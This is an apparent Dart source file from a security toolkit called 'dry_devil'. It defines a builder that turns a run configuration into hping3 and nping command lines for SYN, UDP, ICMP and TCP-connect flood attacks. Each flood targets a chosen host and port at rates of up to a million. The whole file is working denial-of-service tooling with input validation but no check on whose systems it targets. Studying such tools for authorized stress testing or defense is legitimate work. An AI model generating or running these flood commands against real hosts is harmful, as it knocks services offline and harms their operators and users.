import 'package:dry_devil/core/result/result.dart';
import 'package:dry_devil/modules/dos/entities/dos_run_config.dart';
import 'package:dry_devil/modules/dos/services/command_builder/dos_argv_support.dart';
import 'package:dry_devil/modules/dos/services/command_builder/i_dos_argv_builder.dart';

/// Builds L4 flood invocations (hping3 for SYN/UDP/ICMP, nping for TCP
/// connect).
final class TransportFloodArgvBuilder implements IDosArgvBuilder {
  const TransportFloodArgvBuilder();

  @override
  Result<List<String>> build(DosRunConfig config) {
    return switch (config.techniqueId) {
      'syn_flood' => _hping(config, _HpingMode.syn),
      'udp_flood' => _hping(config, _HpingMode.udp),
      'icmp_flood' => _hping(config, _HpingMode.icmp),
      'tcp_connect_flood' => _nping(config),
      _ => DosArgvSupport.invalid('technique'),
    };
  }

  Result<List<String>> _hping(DosRunConfig config, _HpingMode mode) {
    final target = DosArgvSupport.asString(config.target);
    if (target == null || !DosArgvSupport.isHost(target)) {
      return DosArgvSupport.invalid('target');
    }

    final rawRate = config.param('rate');
    final rate = DosArgvSupport.intParam(config, 'rate');
    if (rawRate != null && rate == null) {
      return DosArgvSupport.invalid('rate');
    }
    if (rate != null && !DosArgvSupport.inRange(rate, min: 1, max: 1000000)) {
      return DosArgvSupport.invalid('rate');
    }

    final argv = <String>['hping3'];
    switch (mode) {
      case _HpingMode.syn:
      case _HpingMode.udp:
        final port = DosArgvSupport.intParam(config, 'port', fallback: 80);
        if (!DosArgvSupport.isPort(port)) {
          return DosArgvSupport.invalid('port');
        }
        if (mode == _HpingMode.syn) {
          argv.addAll(['-S', '-p', '$port']);
        } else {
          argv.addAll(['--udp', '-p', '$port']);
        }
      case _HpingMode.icmp:
        argv.add('--icmp');
    }

    argv.addAll(DosArgvSupport.hpingRateArgs(rate));
    argv.add(target);
    return Success<List<String>>(argv);
  }

  Result<List<String>> _nping(DosRunConfig config) {
    final target = DosArgvSupport.asString(config.target);
    if (target == null || !DosArgvSupport.isHost(target)) {
      return DosArgvSupport.invalid('target');
    }

    final port = DosArgvSupport.intParam(config, 'port', fallback: 80);
    if (!DosArgvSupport.isPort(port)) {
      return DosArgvSupport.invalid('port');
    }

    final rate = DosArgvSupport.intParam(config, 'rate', fallback: 100);
    if (!DosArgvSupport.inRange(rate, min: 1, max: 1000000)) {
      return DosArgvSupport.invalid('rate');
    }

    return Success<List<String>>([
      'nping',
      '--tcp-connect',
      '-p',
      '$port',
      '--rate',
      '$rate',
      target,
    ]);
  }
}

enum _HpingMode { syn, udp, icmp }
